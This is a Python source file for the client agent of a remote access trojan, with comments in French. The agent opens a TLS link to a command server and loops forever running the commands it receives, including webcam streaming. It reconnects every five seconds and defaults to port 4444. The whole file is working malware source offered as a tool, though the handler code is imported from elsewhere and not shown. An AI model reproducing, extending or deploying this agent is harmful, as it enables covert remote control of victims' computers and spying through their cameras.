import argparse
import logging
import socket
import sys
import time

from rat.client.handlers import COMMANDS, handle_webcam_stream
from rat.common.protocol import recv_msg, send_msg
from rat.common.tls import create_client_context

log = logging.getLogger(__name__)


# agent qui se connecte au serveur et execute les commandes recues
class Agent:
    def __init__(self, host, port, ca_path):
        self.host = host
        self.port = port
        self.ca_path = ca_path
        self.sock = None

    # ouvre la connexion TLS vers le serveur
    def connect(self):
        ctx = create_client_context(self.ca_path)
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock = ctx.wrap_socket(raw, server_hostname="localhost")
        self.sock.connect((self.host, self.port))
        log.info("connected to %s:%d", self.host, self.port)

    # boucle qui attend les commandes du serveur
    def run(self):
        while True:
            msg = recv_msg(self.sock)
            if msg is None:
                log.info("server closed connection")
                break
            response = self._handle(msg)
            if response is not None:
                send_msg(self.sock, response)

    # envoie la commande vers le bon handler
    def _handle(self, msg):
        cmd = msg.get("command")
        args = msg.get("args", {})
        log.debug("received command: %s", cmd)

        if cmd == "webcam_stream":
            handle_webcam_stream(sock=self.sock, **args)
            return None

        entry = COMMANDS.get(cmd)
        if entry is None:
            return {"error": f"unknown command: {cmd}"}

        try:
            return entry["fn"](**args)
        except Exception as exc:
            log.exception("handler error for %s", cmd)
            return {"error": str(exc)}

    # ferme la connexion
    def close(self):
        if self.sock:
            self.sock.close()


# boucle de reconnexion : retente toutes les 5s si le serveur coupe
def connect_loop(host, port, ca_path):
    while True:
        agent = Agent(host, port, ca_path)
        try:
            agent.connect()
            agent.run()
        except (ConnectionRefusedError, ConnectionResetError, OSError) as exc:
            log.warning("connection lost: %s", exc)
        finally:
            agent.close()
        log.info("reconnecting in 5 seconds...")
        time.sleep(5)


# lit les arguments en ligne de commande
def parse_args():
    parser = argparse.ArgumentParser(description="RAT client agent")
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=4444)
    parser.add_argument("--ca", default="certs/ca.pem")
    parser.add_argument("-v", "--verbose", action="store_true")
    return parser.parse_args()


# point d'entree principal du client
def main():
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    )

    try:
        connect_loop(args.host, args.port, args.ca)
    except KeyboardInterrupt:
        pass
    except Exception as err:
        log.error("fatal: %s", err)
        sys.exit(1)
